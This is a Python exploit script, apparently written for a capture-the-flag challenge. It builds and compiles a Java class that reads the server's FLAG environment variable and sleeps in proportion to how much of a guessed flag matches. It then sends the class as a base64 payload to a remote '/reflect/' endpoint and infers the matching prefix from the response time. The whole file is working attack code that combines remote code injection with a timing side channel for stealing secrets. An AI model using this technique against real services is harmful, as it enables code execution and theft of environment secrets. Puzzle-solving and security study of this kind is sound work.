import subprocess, os

BASE="/home/shirobana/web"; HOST="http://110.42.47.164:32008/reflect/"
CLS="PP"; D=BASE+"/ppdir"; os.makedirs(D,exist_ok=True)

cand="ISCTF{bc9b0483a33a9f8227e2008369bc50d0}"   # last read candidate
# sleep n*200ms where n = length of matching prefix (0..len). max ~7.8s
src=('public class %s { public static void open() { '
     'try { String f=System.getenv("FLAG"); if(f==null) f=System.getenv("flag"); '
     'String p="%s"; if(f==null) return; '
     'int n=0; int m=Math.min(f.length(),p.length()); '
     'while(n<m && f.charAt(n)==p.charAt(n)) n++; '
     'Thread.sleep((long)n*200L); } catch(Throwable e){} } }')%(CLS,cand)
open(BASE+"/"+CLS+".java","w").write(src)
subprocess.run(["java","-jar",BASE+"/ecj.jar","-21","-cp",BASE+"/latch4.jar","-d",D,BASE+"/"+CLS+".java"],capture_output=True)
pay=subprocess.run(["java","-cp",BASE+"/classes:"+D+":"+BASE+"/latch4.jar","Gen",D+"/"+CLS+".class"],capture_output=True,text=True,cwd=BASE).stdout.strip()
t=float(subprocess.run(["curl","-s","-o","/dev/null","-w","%{time_total}","--max-time","12","-X","POST","--data-urlencode","b64="+pay,HOST],capture_output=True,text=True).stdout.strip())
n=max(0,round((t-0.16)/0.2))
print("t=%.3f -> matching prefix length = %d / %d"%(t,n,len(cand)),flush=True)
print("candidate:",cand,flush=True)
print("matched part:",cand[:n],flush=True)
print("mismatch at idx",n,"-> char in candidate:",(cand[n] if n<len(cand) else "<end>"),flush=True)
